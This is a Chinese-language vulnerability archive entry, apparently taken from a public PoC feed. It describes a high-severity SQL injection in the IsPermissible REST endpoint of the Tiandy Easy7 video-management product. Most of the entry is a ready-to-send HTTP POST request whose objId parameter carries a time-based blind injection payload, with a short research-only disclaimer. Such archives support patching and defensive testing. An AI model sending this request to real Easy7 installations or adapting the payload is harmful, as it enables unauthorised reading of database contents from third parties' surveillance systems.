---
title: 天地伟业Easy7 IsPermissible 存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 天地伟业
product: 天地伟业Easy7
published: '2026-05-10'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2026-11182.html
biupoc_url: https://poc.biu.life/ti/9iunIN1riyQJjlp1jCcZqm8KmHRUHHnb8o0Exef3L_uSTtOzPbW75slCKpGJOG02b-Rn-UdNXW0j2tF5kY8QczzEfNqwh0nLL0DkJfd8svQ
references:
- https://mrxn.net/jswz/easy7-rest-user-IsPermissible-sqli.html
---

# 天地伟业Easy7 IsPermissible 存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9iunIN1riyQJjlp1jCcZqm8KmHRUHHnb8o0Exef3L_uSTtOzPbW75slCKpGJOG02b-Rn-UdNXW0j2tF5kY8QczzEfNqwh0nLL0DkJfd8svQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：天地伟业Easy7
- **收录日期**：2026-05-10
- **PoC 状态**：Public

## 描述

天地伟业Easy7 IsPermissible 存在SQL注入漏洞，攻击者可以通过构造恶意请求执行任意SQL语句，可能导致敏感信息泄露。

## PoC

```http
POST /Easy7/rest/user/IsPermissible HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
Content-Length: 77
User-Agent: Mozilla/5.0 (Windows NT 6.4; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/41.0.2225.0 Safari/537.36
Connection: close
Accept-Encoding: gzip

userId=1'&objId=' AND (SELECT 4741 FROM (SELECT(SLEEP(8)))SmPB)-- OuaM&type=1
```

独立文件：[`pocs/2026/2026_天地伟业easy7-ispermissible-存在sql注入漏洞.http`](../../pocs/2026/2026_天地伟业easy7-ispermissible-存在sql注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2026-11182.html
- https://mrxn.net/jswz/easy7-rest-user-IsPermissible-sqli.html
